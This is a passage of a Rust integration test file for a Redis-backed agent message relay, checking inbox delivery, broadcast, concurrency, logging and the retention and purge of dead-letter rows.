//! Store behaviour against a real Redis.
//!
//! Needs `IX_RELAY_TEST_URL` (`make test-redis` starts a throwaway container and
//! sets it). Without it each test returns early and says so on stderr.
#![expect(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "test code: a failed unwrap/expect is the failure signal"
)]

use std::{
    collections::{BTreeMap, HashSet},
    num::NonZeroUsize,
    ops::{Deref, DerefMut},
    thread,
    time::Duration,
};

use ix_trace_rs::trace;
use redis::Commands;
use relay_core::{
    AgentName, CLAUDE_OPERATOR_CLAIM_KIND, Claim, Error, Escalation, EscalationFiling,
    EscalationStatus, HerdrPlaceIds, HookHealthEntry, IdentityCommit, MachineName, Message, PaneId,
    PaneRef, Place, PlaceRefresh, Popper, Registration, Relay, SessionId, Target,
    directory_observation::{SourceAssociation, SourceDomain},
};
use relay_test_support::registration::{NativeRecord, QualifiedRegistry, policies};

struct Store {
    relay: Relay,
    url: String,
    prefix: String,
    owners: BTreeMap<MachineName, QualifiedRegistry>,
    records: BTreeMap<AgentName, NativeRecord>,
}
impl Store {
    fn connect(url: &str, prefix: String) -> Self {
        Self {
            relay: Relay::connect(url, Duration::from_secs(2))
                .unwrap()
                .with_prefix(prefix.clone())
                .with_machine_policies(policies()),
            url: url.into(),
            prefix,
            owners: BTreeMap::new(),
            records: BTreeMap::new(),
        }
    }
    fn enroll(&mut self, registration: Registration, source: SourceAssociation) -> NativeRecord {
        self.enroll_source(registration, source, None)
    }
    fn enroll_with_home(
        &mut self,
        registration: Registration,
        source: SourceAssociation,
        home: &str,
    ) -> NativeRecord {
        self.enroll_source(registration, source, Some(home))
    }
    fn enroll_source(
        &mut self,
        registration: Registration,
        source: SourceAssociation,
        home: Option<&str>,
    ) -> NativeRecord {
        let owner = self
            .owners
            .entry(registration.machine.clone())
            .or_insert_with(|| QualifiedRegistry::new(registration.machine.clone()));
        self.relay = owner.configure(
            Relay::connect(&self.url, Duration::from_secs(2))
                .unwrap()
                .with_prefix(self.prefix.clone()),
        );
        let record = match home {
            Some(home) => owner.admit_with_home(registration, source, None, home.into()),
            None => owner.admit(registration, source, None),
        };
        owner.enroll(&mut self.relay, &record);
        self.records
            .insert(record.registration.name.clone(), record.clone());
        let candidates: Vec<_> = self
            .records
            .values()
            .filter(|candidate| candidate.registration.machine == record.registration.machine)
            .map(|candidate| candidate.registration.clone())
            .collect();
        owner.publish(&mut self.relay, &candidates);
        record
    }
    fn relocate(&mut self, registration: Registration, source: SourceAssociation) {
        let owner = self.owners.get(&registration.machine).unwrap();
        let record = owner.relocate(&mut self.relay, registration, source);
        self.records
            .insert(record.registration.name.clone(), record);
    }
}
impl Deref for Store {
    type Target = Relay;
    fn deref(&self) -> &Relay {
        &self.relay
    }
}
impl DerefMut for Store {
    fn deref_mut(&mut self) -> &mut Relay {
        &mut self.relay
    }
}

fn relay(test: &str) -> Option<Store> {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping {test}: IX_RELAY_TEST_URL unset (run `make test-redis`)");
        return None;
    };
    Some(Store::connect(
        &url,
        format!("test:{}:{test}:", std::process::id()),
    ))
}

fn retain_dead_letter_rounds(store: &mut Store, rounds: usize) {
    for _ in 0..rounds {
        let mut cursor = 0;
        loop {
            cursor = store.retain_dead_letters(cursor).unwrap();
            if cursor == 0 {
                break;
            }
        }
    }
}

/// A hook's claim: what these pops are for; nothing here waits for a lease.
fn hook() -> Claim {
    Claim::new(Popper::Hook)
}

fn name(s: &str) -> AgentName {
    if s.starts_with("session/") {
        return s.parse().unwrap();
    }
    AgentName::for_session(
        &"node-a".parse().unwrap(),
        &format!("sid-{s}").parse().unwrap(),
    )
}

fn register(relay: &mut Store, n: &str) {
    let registration = reg_at(n, &format!("sid-{n}"), &format!("w1:p-{n}"));
    relay.enroll(
        registration,
        source(
            "node-a",
            &format!("sid-{n}"),
            &format!("w1:p-{n}"),
            "store",
            n,
        ),
    );
}

fn source(
    machine: &str,
    session: &str,
    pane: &str,
    workspace: &str,
    tab: &str,
) -> SourceAssociation {
    SourceAssociation {
        domain: SourceDomain::Herdr,
        session: session.parse().unwrap(),
        address: format!("{machine}:{workspace}:{tab}").parse().unwrap(),
        pane: Some(relay_core::registration::PaneLocator {
            machine: machine.parse().unwrap(),
            workspace: "w1".parse().unwrap(),
            tab: format!("w1:t-{pane}").parse().unwrap(),
            pane: pane.parse().unwrap(),
        }),
    }
}

fn eid(s: &str) -> relay_core::EscalationId {
    s.parse().unwrap()
}

fn m22_purge_script() -> String {
    [
        include_str!("../src/store/lua/common.lua"),
        include_str!("../src/store/lua/receipt_core.lua"),
        include_str!("../src/store/lua/receipts.lua"),
        include_str!("../src/store/lua/m22_purge_reported.lua"),
    ]
    .join("\n")
}

fn eval_m22_purge(
    raw: &mut redis::Connection,
    script: &str,
    dead: &str,
    meta: &str,
    stream: &str,
    entry: &str,
    id: &str,
    now_ms: i64,
) -> i64 {
    redis::cmd("EVAL")
        .arg(script)
        .arg(2)
        .arg(dead)
        .arg(meta)
        .arg(entry)
        .arg(id)
        .arg(now_ms)
        .arg(30 * 24 * 60 * 60 * 1_000_i64)
        .arg(relay_core::DEAD_LETTER_CAP)
        .arg(serde_json::json!({"event_type":"E140 retention.expired"}).to_string())
        .arg("sender")
        .arg("recipient")
        .arg("recipient")
        .arg(0)
        .arg(stream)
        .arg(meta)
        .query(raw)
        .unwrap()
}

#[test]
#[trace("FR-1585-M22-T10", "FR-1585-M22-T11")]
fn m22_report_cursor_resumes_after_restart_across_multiple_pages() {
    let Some(mut store) = relay("m22-report-cursor-restart") else {
        return;
    };
    let recipient = name("m22-report-cursor");
    let dead = format!("{}deadletter:{recipient}", store.prefix);
    let meta = format!("{}receipt-meta", store.prefix);
    let mut raw = redis::Client::open(store.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let _: usize = raw.rpush(&dead, vec![b'x'; 512 * 1024 + 1]).unwrap();
    let _: usize = raw.rpush(&dead, vec![b'y'; 512 * 1024 + 1]).unwrap();
    let mut rows = redis::pipe();
    for index in 0..130 {
        rows.cmd("RPUSH")
            .arg(&dead)
            .arg(format!("corrupt-m22-row-{index}"))
            .ignore();
    }
    rows.query::<()>(&mut raw).unwrap();

    retain_dead_letter_rounds(&mut store, 1);
    let report_keys: Vec<String> = raw.hkeys(&meta).unwrap();
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| {
                key.starts_with("m22:report:undecodable:")
                    || key.starts_with("m22:report:oversized:")
            })
            .count(),
        1,
        "one oversized corrupt row is isolated in its own bounded page"
    );
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| key.starts_with("m22:report:oversized:"))
            .count(),
        1,
        "oversized data uses its fail-closed marker namespace"
    );
    let _: usize = raw.rpush(&dead, "appended-during-report-a").unwrap();

    let url = store.url.clone();
    let prefix = store.prefix.clone();
    drop(store);
    let mut restarted = Store::connect(&url, prefix);
    retain_dead_letter_rounds(&mut restarted, 1);
    let report_keys: Vec<String> = raw.hkeys(&meta).unwrap();
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| {
                key.starts_with("m22:report:undecodable:")
                    || key.starts_with("m22:report:oversized:")
            })
            .count(),
        2,
        "the second oversized row advances by one and does not starve later rows"
    );
    let _: usize = raw.rpush(&dead, "appended-during-report-b").unwrap();
    retain_dead_letter_rounds(&mut restarted, 1);
    let report_keys: Vec<String> = raw.hkeys(&meta).unwrap();
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| {
                key.starts_with("m22:report:undecodable:")
                    || key.starts_with("m22:report:oversized:")
            })
            .count(),
        130,
        "the report pass advances through its captured high-water mark"
    );
    retain_dead_letter_rounds(&mut restarted, 1);
    let report_keys: Vec<String> = raw.hkeys(&meta).unwrap();
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| {
                key.starts_with("m22:report:undecodable:")
                    || key.starts_with("m22:report:oversized:")
            })
            .count(),
        132,
        "appends wait until the next report pass"
    );
    retain_dead_letter_rounds(&mut restarted, 2);
    retain_dead_letter_rounds(&mut restarted, 2);
    retain_dead_letter_rounds(&mut restarted, 4);
    let report_keys: Vec<String> = raw.hkeys(&meta).unwrap();
    assert_eq!(
        report_keys
            .iter()
            .filter(|key| {
                key.starts_with("m22:report:undecodable:")
                    || key.starts_with("m22:report:oversized:")
            })
            .count(),
        134,
        "the next high-water pass observes arrivals that followed the prior snapshot"
    );
}

#[test]
#[trace("FR-1585-M22-T12")]
fn m22_purge_cursor_revisits_rows_shifted_by_removal() {
    let Some(mut store) = relay("m22-purge-cursor-shift") else {
        return;
    };
    let recipient = name("m22-purge-cursor");
    let sender = name("m22-purge-sender");
    let dead = format!("{}deadletter:{recipient}", store.prefix);
    let meta = format!("{}receipt-meta", store.prefix);
    let cursor_key = format!("m22:cursor:{recipient}");
    let mut raw = redis::Client::open(store.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let mut setup = redis::pipe();
    for index in 0..relay_core::DEAD_LETTER_CAP {
        setup
            .cmd("RPUSH")
            .arg(&dead)
            .arg(format!("corrupt-shift-row-{index}"))
            .ignore();
    }
    for id in ["m22-shift-one", "m22-shift-two"] {
        let entry = serde_json::json!({
            "from": sender.to_string(),
            "to": {"Agent": recipient.to_string()},
            "text": id,
            "sent_at_ms": 1,
            "forwarded": false,
            "_relay": {"original": id, "recipient": recipient.to_string()}
        })
        .to_string();
        setup.cmd("RPUSH").arg(&dead).arg(entry).ignore();
        setup
            .cmd("HSET")
            .arg(&meta)
            .arg(format!("m22:report:{id}"))
            .arg(
                serde_json::json!({
                    "event_type":"M22-T11 sender_unreachable",
                    "state":"sender_unreachable",
                    "original_id":id,
                    "sender":sender.to_string(),
                    "recipient":recipient.to_string(),
                    "reason":"test",
                    "retained_at_ms":0,
                    "reported_at_ms":0,
                    "notification_id":null
                })
                .to_string(),
            )
            .ignore();
    }
    setup
        .cmd("HSET")
        .arg(&meta)
        .arg(&cursor_key)
        .arg(format!(
            "{{\"phase\":\"purge\",\"offset\":0,\"purge_remaining\":{}}}",
            relay_core::DEAD_LETTER_CAP + 2
        ))
        .ignore();
    setup.query::<()>(&mut raw).unwrap();

    retain_dead_letter_rounds(&mut store, 1);
    for id in ["m22-shift-one", "m22-shift-two"] {
        assert!(
            raw.hexists::<_, _, bool>(&meta, format!("m22:tombstone:{id}"))
                .unwrap()
        );
    }
    let first: Vec<u8> = redis::cmd("LINDEX")
        .arg(&dead)
        .arg(0)
        .query(&mut raw)
        .unwrap();
    assert_eq!(first, b"corrupt-shift-row-0");
    let cursor: String = raw.hget(&meta, &cursor_key).unwrap();
    let cursor: serde_json::Value = serde_json::from_str(&cursor).unwrap();
    assert_eq!(cursor["phase"], "purge");
    assert_eq!(
        cursor["offset"], 0,
        "removal keeps the next scan at shifted rows"
    );
    assert_eq!(
        cursor["purge_remaining"],
        relay_core::DEAD_LETTER_CAP - 126,
        "the fixed snapshot decreases by every row scanned in the reverse page"
    );
}

#[test]
#[trace("FR-1585-M22-T12")]
fn m22_purge_cursor_finishes_snapshot_under_appends() {
    let Some(mut store) = relay("m22-purge-cursor-appends") else {
        return;
    };
    let recipient = name("m22-purge-cursor-appends");
    let dead = format!("{}deadletter:{recipient}", store.prefix);
    let meta = format!("{}receipt-meta", store.prefix);
    let cursor_key = format!("m22:cursor:{recipient}");
    let mut raw = redis::Client::open(store.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let mut setup = redis::pipe();
    for index in 0..129 {
        setup
            .cmd("RPUSH")
            .arg(&dead)
            .arg(format!("purge-snapshot-row-{index}"))
            .ignore();
    }
    setup
        .cmd("HSET")
        .arg(&meta)
        .arg(&cursor_key)
        .arg(r#"{"phase":"purge","offset":0,"purge_remaining":129}"#)
        .ignore();
    setup.query::<()>(&mut raw).unwrap();

    retain_dead_letter_rounds(&mut store, 1);
    let cursor: String = raw.hget(&meta, &cursor_key).unwrap();
    let cursor: serde_json::Value = serde_json::from_str(&cursor).unwrap();
    assert_eq!(cursor["phase"], "purge");
    assert_eq!(cursor["purge_remaining"], 1);

    let mut arrivals = redis::pipe();
    for index in 0..128 {
        arrivals
            .cmd("RPUSH")
            .arg(&dead)
            .arg(format!("purge-arrival-{index}"))
            .ignore();
    }
    arrivals.query::<()>(&mut raw).unwrap();
    retain_dead_letter_rounds(&mut store, 1);
    let cursor: String = raw.hget(&meta, &cursor_key).unwrap();
    let cursor: serde_json::Value = serde_json::from_str(&cursor).unwrap();
    assert_eq!(cursor["phase"], "report");
    assert_eq!(cursor["report_end"], 257);
}

fn msg(from: &str, to: &str, text: &str, at: i64) -> Message {
    Message {
        from: name(from),
        to: if to == "all" {
            Target::All
        } else {
            Target::Agent(name(to))
        },
        text: text.into(),
        sent_at_ms: at,
        forwarded: false,
        assignment: None,
    }
}

const MAX: NonZeroUsize = NonZeroUsize::new(50).unwrap();

#[test]
fn a_sent_message_is_popped_exactly_once_in_order() {
    let Some(mut r) = relay("once") else { return };
    register(&mut r, "tl-lead");
    for text in ["one", "two"] {
        assert_eq!(
            r.send(&msg("qsl-lead", "tl-lead", text, 1)).unwrap(),
            vec![name("tl-lead")]
        );
    }
    let got = r.pop_inbox(&name("tl-lead"), MAX).unwrap();
    assert!(got.rejected.is_empty());
    assert_eq!(
        got.messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        ["one", "two"]
    );
    assert!(
        r.pop_inbox(&name("tl-lead"), MAX)
            .unwrap()
            .messages
            .is_empty()
    );
}

#[test]
#[trace(
    "FR-1585-AC-4",
    "FR-1585-M22-T10",
    "FR-1585-M22-T12",
    "FR-1585-M22-T13"
)]
fn ordinary_replay_request_is_durable_but_does_not_mint_authority_or_enqueue() {
    let Some(mut store) = relay("m22-replay-request") else {
        return;
    };
    let sender = reg_at("sender", "sid-m22-sender", "w1:p-m22-sender");
    let recipient = reg_at("recipient", "sid-m22-recipient", "w1:p-m22-recipient");
    store.enroll(
        sender.clone(),
        source(
            "node-a",
            "sid-m22-sender",
            "w1:p-m22-sender",
            "store",
            "sender",
        ),
    );
    store.enroll(
        recipient.clone(),
        source(
            "node-a",
            "sid-m22-recipient",
            "w1:p-m22-recipient",
            "store",
            "recipient",
        ),
    );
    let sender_address = sender.full_address().unwrap();
    store
        .send_once(
            &Message {
                from: sender_address.to_string().parse().unwrap(),
                to: Target::Agent(recipient.name.clone()),
                text: "retained original".into(),
                sent_at_ms: 1,
                forwarded: false,
                assignment: None,
            },
            "m22-send-once-original",
        )
        .unwrap();
    let original_id = store.log_tail_id().unwrap();
    let popped = store
        .pop_inbox_budget(
            &recipient.name,
            NonZeroUsize::new(1).unwrap(),
            10_000,
            hook(),
        )
        .unwrap();
    let batch = popped.batch.unwrap();
    assert_eq!(
        store
            .dead_letter_batch(
                &recipient.name,
                batch,
                Popper::Hook,
                relay_core::receipts::DeadLetterReason::DeliveryUnconfirmed,
            )
            .unwrap(),
        1
    );

    assert!(
        store
            .request_ordinary_replay(&sender.name, &original_id)
            .unwrap()
    );
    assert!(
        !store
            .request_ordinary_replay(&sender.name, &original_id)
            .unwrap()
    );
    assert_eq!(store.inbox_len(&recipient.name).unwrap(), 0);
    let mut raw = redis::Client::open(store.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let stored: String = raw
        .hget(
            format!("{}receipt-meta", store.prefix),
            format!("m22:replay-request:{original_id}"),
        )
        .unwrap();
    let request: relay_core::ReplayRequest = serde_json::from_str(&stored).unwrap();
    assert_eq!(request.original_id, original_id);
    assert_eq!(request.requester, sender_address);
    assert_eq!(request.recipient, recipient.full_address().unwrap());
    assert_eq!(
        request.valid_for_ms,
        relay_core::validity::DEFAULT_VALIDITY_MS
    );
    assert!(
        serde_json::from_str::<serde_json::Value>(&stored)
            .unwrap()
            .get("retained_message")
            .is_none()
    );

    retain_dead_letter_rounds(&mut store, 32);
    assert_eq!(store.publish_validity_notices().unwrap(), 1);
    let notices = store
        .peek_inbox(&sender.name, NonZeroUsize::new(10).unwrap())
        .unwrap();
    assert_eq!(notices.messages.len(), 1);
    assert!(notices.messages[0].text.contains(&original_id));
    assert_eq!(
        store
            .dead_letters(&recipient.name, NonZeroUsize::new(10).unwrap())
            .unwrap()
            .messages
            .len(),
        1,
        "a freshly reported row is younger than P12"
    );

    let report_key = format!("m22:report:{original_id}/1");
    let report_raw: String = raw
        .hget(format!("{}receipt-meta", store.prefix), &report_key)
        .unwrap();
    let mut report: serde_json::Value = serde_json::from_str(&report_raw).unwrap();
    report["retained_at_ms"] = serde_json::json!(0);
    let _: usize = raw
        .hset(
            format!("{}receipt-meta", store.prefix),
            &report_key,
            serde_json::to_string(&report).unwrap(),
        )
        .unwrap();
    retain_dead_letter_rounds(&mut store, 32);
    assert_eq!(
        store
            .dead_letters(&recipient.name, NonZeroUsize::new(10).unwrap())
            .unwrap()
            .messages
            .len(),
        1,
        "age alone cannot evict one of the newest 10,000 rows"
    );
    let retained_entry: Vec<u8> = redis::cmd("LINDEX")
        .arg(format!("{}deadletter:{}", store.prefix, recipient.name))
        .arg(0)
        .query(&mut raw)
        .unwrap();
    let (seconds, micros): (i64, i64) = redis::cmd("TIME").query(&mut raw).unwrap();
    report["retained_at_ms"] = serde_json::json!(seconds * 1_000 + micros / 1_000);
    let recent_report = serde_json::to_string(&report).unwrap();
    let _: usize = raw
        .hset(
            format!("{}receipt-meta", store.prefix),
            &report_key,
            &recent_report,
        )
        .unwrap();
    let _: usize = raw
        .lpush(
            format!("{}deadletter:{}", store.prefix, recipient.name),
            "undecodable retained row",
        )
        .unwrap();
    let mut over_count = redis::pipe();
    for _ in 0..relay_core::DEAD_LETTER_CAP {
        over_count
            .cmd("RPUSH")
            .arg(format!("{}deadletter:{}", store.prefix, recipient.name))
            .arg("undecodable retained record")
            .ignore();
    }
    over_count.query::<()>(&mut raw).unwrap();
    retain_dead_letter_rounds(&mut store, 32);
    let dead_count: usize = raw
        .llen(format!("{}deadletter:{}", store.prefix, recipient.name))
        .unwrap();
    assert_eq!(dead_count, relay_core::DEAD_LETTER_CAP + 2);
    let still_retained: Vec<u8> = redis::cmd("LINDEX")
        .arg(format!("{}deadletter:{}", store.prefix, recipient.name))
        .arg(1)
        .query(&mut raw)
        .unwrap();
    assert_eq!(still_retained, retained_entry, "count alone does not purge");
    let _: usize = raw
        .hdel(format!("{}receipt-meta", store.prefix), &report_key)
        .unwrap();
    retain_dead_letter_rounds(&mut store, 32);
    let still_unreported: Vec<u8> = redis::cmd("LINDEX")
        .arg(format!("{}deadletter:{}", store.prefix, recipient.name))
        .arg(1)
        .query(&mut raw)
        .unwrap();
    assert_eq!(still_unreported, retained_entry, "no report means no purge");
    report["retained_at_ms"] = serde_json::json!(0);
    let _: usize = raw
        .hset(
            format!("{}receipt-meta", store.prefix),
            &report_key,
            serde_json::to_string(&report).unwrap(),
        )
        .unwrap();
    retain_dead_letter_rounds(&mut store, 32);
    let dead_count: usize = raw
        .llen(format!("{}deadletter:{}", store.prefix, recipient.name))
        .unwrap();
    assert_eq!(dead_count, relay_core::DEAD_LETTER_CAP + 1);
    let first: Vec<u8> = redis::cmd("LINDEX")
        .arg(format!("{}deadletter:{}", store.prefix, recipient.name))
        .arg(0)
        .query(&mut raw)
        .unwrap();
    assert_eq!(first, b"undecodable retained row");
    let tombstone: String = raw
        .hget(
            format!("{}receipt-meta", store.prefix),
            format!("m22:tombstone:{original_id}/1"),
        )
        .unwrap();
    let tombstone: serde_json::Value = serde_json::from_str(&tombstone).unwrap();
    assert_eq!(tombstone["event_type"], "E140 retention.expired");
    let original_history: redis::streams::StreamRangeReply = redis::cmd("XRANGE")
        .arg(format!("{}log", store.prefix))
        .arg(&original_id)
        .arg(&original_id)
        .query(&mut raw)
        .unwrap();
    assert_eq!(original_history.ids.len(), 1, "history is preserved");
}

#[test]
#[trace("FR-1585-AC-4", "FR-1585-M22-T12")]
fn m22_purge_requires_report_age_and_count_with_inclusive_age_boundary() {
    let Some(store) = relay("m22-purge-boundaries") else {
        return;
    };
    let mut raw = redis::Client::open(store.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let dead = format!("{}deadletter:recipient", store.prefix);
    let meta = format!("{}receipt-meta", store.prefix);
    let stream = format!("{}receipt-stream", store.prefix);
    let script = m22_purge_script();
    let age = 30 * 24 * 60 * 60 * 1_000_i64;
    let old = 1_000_i64;
    let boundary = old + age;
    let _: String = redis::cmd("XADD")
        .arg(&stream)
        .arg("*")
        .arg("event")
        .arg("{}")
        .query(&mut raw)
        .unwrap();

    let marker = |id: &str, state: &str, retained_at_ms: i64| {
        serde_json::json!({
            "event_type":"M22-T11 sender_reported",
            "state":state,
            "original_id":id,
            "sender":"sender",
            "recipient":"recipient",
            "reason":"test",
            "retained_at_ms":retained_at_ms,
            "reported_at_ms":1,
            "notification_id":null
        })
        .to_string()
    };
    let push_filler = |raw: &mut redis::Connection, count: usize, label: &str| {
        let mut pipe = redis::pipe();
        for index in 0..count {
            pipe.cmd("RPUSH")
                .arg(&dead)
                .arg(format!("{label}-{index}"))
                .ignore();
        }
        pipe.query::<()>(raw).unwrap();
    };

    let equality_id = "m22-boundary/equality";
    let equality_entry = "equality-original";
    let _: usize = raw
        .hset(
            &meta,
            format!("m22:report:{equality_id}"),
            marker(equality_id, "reported", old),
        )
        .unwrap();
    let _: usize = raw.rpush(&dead, equality_entry).unwrap();
    push_filler(&mut raw, relay_core::DEAD_LETTER_CAP, "equal-filler");
    assert_eq!(
        eval_m22_purge(
            &mut raw,
            &script,
            &dead,
            &meta,
            &stream,
            equality_entry,
            equality_id,
            boundary - 1
        ),
        0,
        "one millisecond before P12 is retained even above the count threshold"
    );
    assert_eq!(
        eval_m22_purge(
            &mut raw,
            &script,
            &dead,
            &meta,
            &stream,
            equality_entry,
            equality_id,
            boundary
        ),
        1,
        "the age boundary is inclusive once the count boundary is also crossed"
    );

    let count_id = "m22-boundary/count-only";
    let count_entry = "count-only-original";
    let _: usize = redis::cmd("DEL").arg(&dead).query(&mut raw).unwrap();
    let _: usize = raw
        .hset(
            &meta,
            format!("m22:report:{count_id}"),
            marker(count_id, "reported", old),
        )
        .unwrap();
    let _: usize = raw.rpush(&dead, count_entry).unwrap();
    push_filler(&mut raw, relay_core::DEAD_LETTER_CAP - 1, "count-filler");
    assert_eq!(
        eval_m22_purge(
            &mut raw,
            &script,
            &dead,
            &meta,
            &stream,
            count_entry,
            count_id,
            boundary
        ),
        0,
        "age alone cannot purge at exactly the newest-row cap"
    );
    let _: usize = raw.rpush(&dead, "count-threshold-crossed").unwrap();
    assert_eq!(
        eval_m22_purge(
            &mut raw,
            &script,
            &dead,
            &meta,
            &stream,
            count_entry,
            count_id,
            boundary
        ),
        1,
        "both age and count permit purge"
    );

    let unreported_id = "m22-boundary/not-reported";
    let unreported_entry = "unreported-original";
    let _: usize = redis::cmd("DEL").arg(&dead).query(&mut raw).unwrap();
    let _: usize = raw.rpush(&dead, unreported_entry).unwrap();
    push_filler(&mut raw, relay_core::DEAD_LETTER_CAP, "unreported-filler");
    assert_eq!(
        eval_m22_purge(
            &mut raw,
            &script,
            &dead,
            &meta,
            &stream,
            unreported_entry,
            unreported_id,
            boundary
        ),
        0,
        "age and count do not permit purge without the report marker"
    );
}

#[test]
fn pop_takes_at_most_max_and_leaves_the_rest() {
    let Some(mut r) = relay("max") else { return };
    register(&mut r, "tl-lead");
    for i in 0..3 {
        r.send(&msg("qsl-lead", "tl-lead", &i.to_string(), 1))
            .unwrap();
    }
    let two = NonZeroUsize::new(2).unwrap();
    assert_eq!(
        r.pop_inbox(&name("tl-lead"), two).unwrap().messages.len(),
        2
    );
    assert_eq!(
        r.pop_inbox(&name("tl-lead"), two).unwrap().messages[0].text,
        "2"
    );
}

#[test]
fn concurrent_consumers_never_deliver_a_message_twice() {
    let Some(mut r) = relay("race") else { return };
    register(&mut r, "tl-lead");
    for i in 0..200 {
        r.send(&msg("qsl-lead", "tl-lead", &i.to_string(), 1))
            .unwrap();
    }
    let prefix = format!("test:{}:race:", std::process::id());
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let consumers = (0..4).map(|_| {
        let (url, prefix) = (url.clone(), prefix.clone());
        thread::spawn(move || {
            let mut r = Relay::connect(&url, Duration::from_secs(2))
                .unwrap()
                .with_prefix(prefix);
            let mut seen = Vec::new();
            loop {
                let batch = r
                    .pop_inbox(&name("tl-lead"), NonZeroUsize::new(7).unwrap())
                    .unwrap();
                if batch.messages.is_empty() {
                    return seen;
                }
                seen.extend(batch.messages.into_iter().map(|m| m.message.text));
            }
        })
    });
    let all: Vec<String> = consumers.flat_map(|h| h.join().unwrap()).collect();
    let unique: HashSet<&String> = all.iter().collect();
    assert_eq!(all.len(), 200, "every message delivered");
    assert_eq!(unique.len(), 200, "no message delivered twice");
}

#[test]
fn broadcast_reaches_everyone_but_the_sender() {
    let Some(mut r) = relay("all") else { return };
    for n in ["qsl-lead", "tl-lead", "ir-lead"] {
        register(&mut r, n);
    }
    let to = r.send(&msg("qsl-lead", "all", "hi", 1)).unwrap();
    assert_eq!(to, vec![name("ir-lead"), name("tl-lead")]);
    assert!(
        r.pop_inbox(&name("qsl-lead"), MAX)
            .unwrap()
            .messages
            .is_empty()
    );
    let got = r.pop_inbox(&name("ir-lead"), MAX).unwrap();
    assert_eq!(got.messages, vec![msg("qsl-lead", "all", "hi", 1)]);
    assert_eq!(got.messages[0].to, Target::All);
}

#[test]
fn sending_to_an_unregistered_lead_is_refused_and_queues_nothing() {
    let Some(mut r) = relay("unknown") else {
        return;
    };
    let err = r.send(&msg("qsl-lead", "tl-laed", "typo", 1)).unwrap_err();
    assert!(matches!(err, Error::UnknownAgent(n) if n == name("tl-laed")));
    assert!(r.log(0, 10).unwrap().is_empty());
}

#[test]
fn log_keeps_history_after_delivery_and_filters_by_time() {
    let Some(mut r) = relay("log") else { return };
    register(&mut r, "tl-lead");
    r.send(&msg("qsl-lead", "tl-lead", "kept", 1)).unwrap();
    r.pop_inbox(&name("tl-lead"), MAX).unwrap();
    let log = r.log(0, 10).unwrap();
    assert_eq!(log, vec![msg("qsl-lead", "tl-lead", "kept", 1)]);
    assert!(
        r.log(i64::MAX / 2, 10).unwrap().is_empty(),
        "nothing logged in the far future"
    );
}

#[test]
fn log_returns_the_most_recent_max_entries_oldest_first() {
    let Some(mut r) = relay("logmax") else { return };
    register(&mut r, "tl-lead");
    for i in 0..5 {
        r.send(&msg("qsl-lead", "tl-lead", &i.to_string(), 1))
            .unwrap();
    }
    // 5 entries logged, only 3 asked for: must be the newest 3, not the oldest.
    let log = r.log(0, 3).unwrap();
    assert_eq!(
        log.iter().map(|m| m.text.as_str()).collect::<Vec<_>>(),
        ["2", "3", "4"]
    );
}

#[test]
fn log_since_returns_all_retained_messages_oldest_first() {
    let Some(mut r) = relay("log-since") else {
        return;
    };
    register(&mut r, "tl-lead");
    r.send(&msg("qsl-lead", "tl-lead", "first", 1)).unwrap();
    let first_entry_id = r.log_tail_id().unwrap();
    let (first_entry_ms, _) = first_entry_id.split_once('-').unwrap();
    let since_ms = first_entry_ms.parse().unwrap();
    for text in ["second", "third"] {
        r.send(&msg("qsl-lead", "tl-lead", text, 1)).unwrap();
    }

    assert_eq!(
        r.log_since(since_ms)
            .unwrap()
            .iter()
            .map(|message| message.text.as_str())
            .collect::<Vec<_>>(),
        ["first", "second", "third"],
        "the actual first stream entry at the inclusive bound is retained"
    );
    assert!(r.log_since(i64::MAX).unwrap().is_empty());
}

#[test]
fn pop_inbox_returns_good_messages_and_reports_bad_ones() {
    let Some(mut r) = relay("badentry") else {
        return;
    };
    register(&mut r, "tl-lead");
    r.send(&msg("qsl-lead", "tl-lead", "good", 1)).unwrap();

    // Reach around the Relay API to write a hand-corrupted entry straight into
    // the inbox list, the way `pop_inbox`'s doc comment describes: "someone
    // wrote to the inbox key by hand".
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let prefix = format!("test:{}:badentry:", std::process::id());
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let _: () = redis::Commands::rpush(
        &mut raw,
        format!("{prefix}inbox:{}", name("tl-lead")),
        "not json",
    )
    .unwrap();

    r.send(&msg("qsl-lead", "tl-lead", "also-good", 2)).unwrap();

    let popped = r.pop_inbox(&name("tl-lead"), MAX).unwrap();
    assert_eq!(
        popped
            .messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        ["good", "also-good"],
        "the one bad entry did not lose the good ones around it"
    );
    assert_eq!(popped.rejected.len(), 1);
    assert!(matches!(&popped.rejected[0], Error::Decode { .. }));
    assert_eq!(r.inflight_len(&name("tl-lead")).unwrap(), 2);
    let dead = r
        .dead_letters(&name("tl-lead"), NonZeroUsize::new(10).unwrap())
        .unwrap();
    assert!(dead.messages.is_empty());
    assert_eq!(
        dead.rejected.len(),
        1,
        "raw corrupt entry stays inspectable"
    );
    let mut redis_conn = redis::Client::open(r.url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let raw: Vec<Vec<u8>> = redis::cmd("LRANGE")
        .arg(format!("{prefix}deadletter:{}", name("tl-lead")))
        .arg(0)
        .arg(-1)
        .query(&mut redis_conn)
        .unwrap();
    assert_eq!(raw, [b"not json".to_vec()]);
}

#[test]
fn requeue_front_restores_order_ahead_of_anything_already_queued() {
    let Some(mut r) = relay("requeue") else {
        return;
    };
    register(&mut r, "tl-lead");
    for text in ["one", "two", "three"] {
        r.send(&msg("qsl-lead", "tl-lead", text, 1)).unwrap();
    }
    let two = NonZeroUsize::new(2).unwrap();
    let popped = r.pop_inbox(&name("tl-lead"), two).unwrap();
    assert_eq!(
        popped
            .messages
            .iter()
            .map(|m| m.text.as_str())
            .collect::<Vec<_>>(),
        ["one", "two"]
    );

